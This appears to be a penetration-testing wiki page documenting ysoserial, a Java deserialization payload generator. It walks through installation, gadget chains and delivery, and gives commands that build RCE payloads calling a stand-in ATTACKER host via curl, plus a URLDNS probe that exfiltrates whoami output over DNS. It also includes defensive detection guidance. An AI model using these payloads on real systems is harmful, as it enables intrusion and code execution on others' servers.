# ysoserial

ysoserial is the reference tool for producing Java deserialization payloads: you name a gadget chain and a command, and it emits a serialized Java object that, when deserialized by a vulnerable app, drives library code to your sink.

> [!warning] Authorized use only
> ysoserial builds working remote-code-execution payloads. Use it only against
> systems you own or are explicitly authorized to test.

---

## Overview

Java's `ObjectInputStream.readObject()` reconstructs a whole object graph and invokes each class's custom callbacks (`readObject`, `readResolve`, `readExternal`). ysoserial exploits that: it ships dozens of **pre-built gadget chains** that "live off the land" using classes commonly on an app's classpath (Apache Commons Collections, Spring, Groovy, ROME, and more). You pick the chain matching a library present on the target and give it a command string; ysoserial serializes the resulting object graph. Feed that graph to a vulnerable deserialization sink and the chain fires into a sink such as `Runtime.exec` — before the application validates anything.

It is the Java counterpart to phpggc (PHP) and ysoserial.net (.NET), and the practical companion to [[Insecure-Deserialization-Chains]].

> [!note] Availability on this system
> A standalone `ysoserial.jar` is **not installed** in this environment, so the
> command syntax below reflects the upstream project documentation rather than
> local `--help` output. A Java runtime **is** present (OpenJDK), and the
> Metasploit Framework bundles a ysoserial payload database under
> `tools/payloads/ysoserial`. Verify the exact invocation against the jar you
> download before relying on it.

---

## Installation

ysoserial is a Java jar; you run it with the local JVM.

```bash
# A JVM is required (present here as OpenJDK)
java -version

# Fetch a pre-built jar (release artifact from the project)
wget https://github.com/frohoff/ysoserial/releases/latest/download/ysoserial-all.jar -O /opt/ysoserial.jar

# Or build from source
git clone https://github.com/frohoff/ysoserial.git
cd ysoserial && mvn clean package -DskipTests
```

Project home: <https://github.com/frohoff/ysoserial>

---

## Usage

The documented invocation is `java -jar ysoserial.jar [payload] '[command]'`, writing the raw serialized object to stdout.

```bash
# List available payload gadgets
java -jar ysoserial.jar

# Generate a CommonsCollections chain that runs a command, save raw bytes
java -jar ysoserial.jar CommonsCollections6 'curl http://ATTACKER/pwned' > cc6.bin

# Inspect the bytes — a Java native stream starts AC ED 00 05
java -jar ysoserial.jar CommonsCollections1 calc.exe | xxd | head
```

Delivering the payload depends on how the app reads it:

```bash
# Raw body to a Java endpoint that deserializes the request
curl -s --data-binary @cc6.bin \
  -H 'Content-Type: application/x-java-serialized-object' \
  http://target/endpoint

# Or base64-encode it into a cookie / parameter
base64 -w0 cc6.bin
```

### Blind detection with URLDNS

The `URLDNS` gadget has **no library dependency and performs no code execution** — it only forces a DNS lookup during deserialization. It is the safest way to confirm "is this blob actually deserialized?"

```bash
java -jar ysoserial.jar URLDNS "http://$(whoami).deser.ATTACKER.oastify.com" > urldns.bin
base64 -w0 urldns.bin
# A DNS hit on your Collaborator/interactsh listener proves the input is deserialized
```

---

## Key Payloads

Gadget names below are verified against the ysoserial payload set bundled with the Metasploit Framework on this host. Which one works depends on the libraries on the **target** classpath.

| Gadget | Depends on (library present on target) |
|---|---|
| `URLDNS` | JDK only — zero-impact blind DNS probe |
| `CommonsCollections1`–`7` | Apache Commons Collections (classic RCE chains) |
| `CommonsBeanutils1` | Apache Commons BeanUtils |
| `Spring1`, `Spring2` | Spring core / AOP |
| `Groovy1` | Groovy runtime |
| `ROME` | ROME feed library |
| `Hibernate1`, `Hibernate2` | Hibernate ORM |
| `Jdk7u21` | JDK 7u21 (no external lib needed) |
| `BeanShell1`, `Click1`, `C3P0`, `JSON1`, `MozillaRhino1/2`, `Myfaces1/2`, `Vaadin1`, `Wicket1`, `Clojure`, `Jython1` | respective libraries on the classpath |

Full verified list on this host: `AspectJWeaver, BeanShell1, C3P0, Click1, Clojure, CommonsBeanutils1, CommonsCollections1–7, FileUpload1, Groovy1, Hibernate1, Hibernate2, JBossInterceptors1, JSON1, JavassistWeld1, Jdk7u21, Jython1, MozillaRhino1, MozillaRhino2, Myfaces1, Myfaces2, ROME, Spring1, Spring2, URLDNS, Vaadin1, Wicket1`.

---

## Where It Fits

ysoserial is the *exploitation* step of the deserialization workflow:

```text
1. Find a serialized Java blob you can influence  (rO0AB… / AC ED 00 05)
2. Confirm it deserializes                        -> ysoserial URLDNS
3. Fingerprint classpath libraries                -> pick a gadget
4. Generate + deliver the RCE chain               -> ysoserial CommonsCollectionsX
```

It pairs with [[Burp-Suite]] (repeater/collaborator for delivery and OOB confirmation) and follows the recognition/triage steps in [[Insecure-Deserialization-Chains]].

---

## Security Considerations

RCE chains execute immediately on the target — never point them at systems outside your engagement scope. Prefer `URLDNS` first; it confirms the bug with no side effects. Command strings are passed to the target's OS shell semantics, so quote carefully and prefer out-of-band callbacks over destructive commands on shared or graded hosts.

---

## Detection

To a defender, a ysoserial payload looks like an inbound Java serialized stream (`AC ED 00 05`, base64 `rO0AB…`) arriving where structured data is expected, followed by an unexpected DNS lookup or outbound connection from the app server. A Java `ObjectInputFilter` (JEP 290) allow-list rejects the gadget classes and turns the attempt into a logged, blocked class-resolution instead of code execution.

---

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `ClassNotFoundException` on target | Chosen gadget's library not on the target classpath | Fingerprint libraries; pick a matching gadget |
| Payload sent but nothing happens | Blob not actually deserialized, or wrong content type | Confirm with `URLDNS`; set `application/x-java-serialized-object` |
| `UnsupportedClassVersionError` building the jar | Local JDK newer/older than project target | Build with a matching JDK or use a release jar |
| Command runs but is garbled | Shell quoting / OS mismatch (Windows vs Linux) | Match command syntax to the target OS |

---

## References

- ysoserial project: <https://github.com/frohoff/ysoserial>
- OWASP – Deserialization Cheat Sheet: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html>
- PortSwigger – Insecure deserialization: <https://portswigger.net/web-security/deserialization>

---

## Related

- [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] — the vulnerability class ysoserial exploits.
- [[Insecure-Deserialization-Chains]] — per-language gadget mechanics and the payload cheat table.
- [[JNDI-Injection-and-Log4Shell]] — a JNDI sink often reached from a Java gadget chain.
- [[Burp-Suite]] — delivery and out-of-band confirmation of the payload.
- [[Web-Application-Penetration-Test]] — web testing hub.
